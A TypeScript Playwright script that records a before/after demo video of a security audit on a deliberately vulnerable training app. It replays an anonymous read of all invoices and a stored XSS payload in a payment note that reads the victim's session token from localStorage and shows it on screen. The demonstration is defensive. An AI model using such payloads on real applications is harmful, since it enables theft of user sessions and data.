/**
 * Records the ~1-minute portfolio video in two passes against the LOCAL stack and app:
 *
 *   node scripts/demo-video.ts before   # with v0-vulnerable checked out (see README, "Reproduce")
 *   node scripts/demo-video.ts after    # on main
 *   node scripts/demo-video.ts join     # → docs/demo.mp4
 *
 * Same two attacks each time (anonymous read of invoices; script in a payment note), then a
 * before/after table of all 15 findings and the report.
 */
import { execFileSync } from 'node:child_process'
import { mkdirSync, readdirSync, readFileSync, renameSync, rmSync } from 'node:fs'
import { join } from 'node:path'
import { chromium, type Page } from '@playwright/test'
import { marked } from 'marked'
import { ALICE, ANON_KEY, API_URL, APP_URL, service } from '../audit/lib.ts'

const phase = process.argv[2] as 'before' | 'after' | 'join'
const tmp = join('docs', '.video-tmp')
const size = { width: 1280, height: 720 }

if (phase === 'join') {
  const list = join(tmp, 'list.txt')
  execFileSync('sh', ['-c', `printf "file 'before.webm'\\nfile 'after.webm'\\n" > ${list}`])
  execFileSync('ffmpeg', [
    '-y', '-loglevel', 'error', '-f', 'concat', '-safe', '0', '-i', list,
    '-c:v', 'libx264', '-pix_fmt', 'yuv420p', '-crf', '28', '-movflags', '+faststart',
    join('docs', 'demo.mp4'),
  ])
  rmSync(tmp, { recursive: true, force: true })
  console.log('docs/demo.mp4 written')
  process.exit(0)
}
if (phase !== 'before' && phase !== 'after') throw new Error('Usage: demo-video.ts before|after|join')

mkdirSync(tmp, { recursive: true })
const browser = await chromium.launch()
const context = await browser.newContext({ viewport: size, recordVideo: { dir: tmp, size } })
const page = await context.newPage()

let currentCaption = ''
async function showCaption(p: Page) {
  await p
    .evaluate((text) => {
      let bar = document.getElementById('demo-caption')
      if (!bar) {
        bar = document.createElement('div')
        bar.id = 'demo-caption'
        Object.assign(bar.style, {
          position: 'fixed', left: '50%', bottom: '28px', transform: 'translateX(-50%)', zIndex: '99999',
          width: 'max-content', maxWidth: '1150px', padding: '12px 20px', borderRadius: '12px', background: 'rgba(15,23,42,0.92)',
          color: '#fff', font: '600 22px/1.35 system-ui, sans-serif', textAlign: 'center', pointerEvents: 'none',
        })
        document.body.appendChild(bar)
      }
      bar.textContent = text
    }, currentCaption)
    .catch(() => {})
}
page.on('load', () => void showCaption(page))
async function caption(text: string, seconds: number) {
  currentCaption = text
  await showCaption(page)
  await page.waitForTimeout(seconds * 1000)
}

function titleCard(title: string, subtitle: string) {
  return `<body style="margin:0;height:100vh;display:grid;place-items:center;background:${
    phase === 'before' ? '#7f1d1d' : '#14532d'
  };color:#fff;font-family:system-ui"><div style="text-align:center"><div style="font:700 56px system-ui">${title}</div>
  <div style="font:400 26px system-ui;margin-top:16px;opacity:.85">${subtitle}</div></div></body>`
}

// --- Title
await page.setContent(
  phase === 'before'
    ? titleCard('Clientdesk, as an AI builder made it', 'Training app · Supabase + React · tag v0-vulnerable')
    : titleCard('After the audit', '15 fixes, one commit each · branch main'),
)
await page.waitForTimeout(2500)

// --- Attack 1: read invoices with only the public key
const attackerPage = `<body style="margin:0;padding:48px;background:#0f172a;color:#e2e8f0;font:20px/1.5 Menlo,monospace">
  <div style="color:#94a3b8">// attacker's browser, not signed in, only the public anon key from the website</div>
  <div style="margin:12px 0 24px;color:#fde68a">fetch("/rest/v1/invoices?select=id,description,amount,owner_id")</div>
  <pre id="out" style="white-space:pre-wrap;font-size:18px">…</pre>
  <script>
    fetch(${JSON.stringify(`${API_URL}/rest/v1/invoices?select=id,description,amount,owner_id`)},
      { headers: { apikey: ${JSON.stringify(ANON_KEY)} } })
      .then(async (r) => { document.getElementById('out').textContent = r.status + ' ' + r.statusText + '\\n' +
        JSON.stringify(await r.json(), null, 2) })
  </script></body>`
await page.setContent(attackerPage)
await caption(
  phase === 'before'
    ? 'No account needed: every invoice of every user comes back'
    : 'The same request now gets "permission denied"',
  6,
)

// --- Attack 2: a client's payment note with a script, opened by the freelancer
const target = 2
const payload =
  'Paid, thanks! <img src="x" onerror="const b=document.createElement(\'div\');' +
  "b.textContent='Stolen session token: '+(localStorage.getItem(Object.keys(localStorage)[0])||'').slice(0,90)+'…';" +
  "Object.assign(b.style,{position:'fixed',top:'0',left:'0',right:'0',padding:'18px',background:'#dc2626',color:'#fff',font:'600 18px monospace',zIndex:9999});" +
  'document.body.appendChild(b)">'
await service().from('invoices').update({ payer_note: payload }).eq('id', target)
try {
  await page.goto(`${APP_URL}/login`)
  await page.getByLabel('Email').fill(ALICE.email)
  await page.getByLabel('Password').fill(ALICE.password)
  await page.getByRole('button', { name: 'Sign in' }).click()
  await page.waitForURL(`${APP_URL}/`)
  await caption('Alice, a freelancer, signs in. Everything looks normal.', 3)
  await page.goto(`${APP_URL}/invoices/${target}`)
  await page.getByText('Note from the client').waitFor()
  await caption(
    phase === 'before'
      ? "A client's payment note runs code in Alice's browser and reads her login token"
      : 'The same note is now shown as harmless text',
    6,
  )
} finally {
  await service().from('invoices').update({ payer_note: null }).eq('id', target)
}

// --- After pass only: the full scoreboard and the report
if (phase === 'after') {
  const rows = (file: string) =>
    readFileSync(file, 'utf8')
      .split('\n')
      .filter((l) => /^\| F\d+ /.test(l))
      .map((l) => l.split('|').map((c) => c.trim()))
  const before = rows('audit/results/v0-vulnerable.md')
  const after = rows('audit/results/fixed.md')
  const badge = (r: string) =>
    `<span style="padding:2px 10px;border-radius:999px;font-weight:600;color:#fff;background:${
      r === 'SAFE' ? '#16a34a' : '#dc2626'
    }">${r}</span>`
  const table = before
    .map(
      (b, i) => `<tr><td>${b[1]}</td><td>${b[2]}</td><td>${b[3]}</td><td>${badge(b[4])}</td>
      <td class="after">${badge(after[i][4])}</td></tr>`,
    )
    .join('')
  await page.setContent(`<body style="margin:0;padding:28px 48px;font:16px/1.3 system-ui;color:#0f172a">
    <h1 style="margin:0 0 12px;color:#3730a3">15 attack scripts, before and after</h1>
    <style>td,th{padding:5px 10px;border-bottom:1px solid #e2e8f0;text-align:left} .after{opacity:0;transition:opacity .4s}</style>
    <table style="border-collapse:collapse;width:100%"><tr><th>#</th><th>Finding</th><th>Severity</th>
    <th>v0-vulnerable</th><th>main</th></tr>${table}</table>
    <script>document.querySelectorAll('.after').forEach((c,i)=>setTimeout(()=>c.style.opacity=1,1500+i*180))</script></body>`)
  await caption('npm run audit:exploits: 15 of 15 attacks worked before, 0 after', 7)

  const report = marked.parse(readFileSync('report/REPORT.md', 'utf8'), { async: false })
  await page.setContent(`<body style="margin:0;padding:40px 120px;font:18px/1.5 system-ui;color:#1e293b">
    <style>h1{color:#3730a3} h2{color:#3730a3} table{border-collapse:collapse} td,th{border:1px solid #cbd5e1;padding:4px 8px}
    blockquote{background:#fffbeb;border-left:4px solid #f59e0b;margin:0;padding:8px 14px} code{background:#f1f5f9}</style>${report}</body>`)
  await caption('A report the owner can read: summary, findings, fixes, how to check them', 4)
  await page.mouse.wheel(0, 900)
  await caption('Every fix is a commit, re-tested in CI on every push', 3)
}

await context.close()
await browser.close()
const video = readdirSync(tmp).find((f) => f.endsWith('.webm') && !['before.webm', 'after.webm'].includes(f))!
renameSync(join(tmp, video), join(tmp, `${phase}.webm`))
console.log(`${tmp}/${phase}.webm written`)
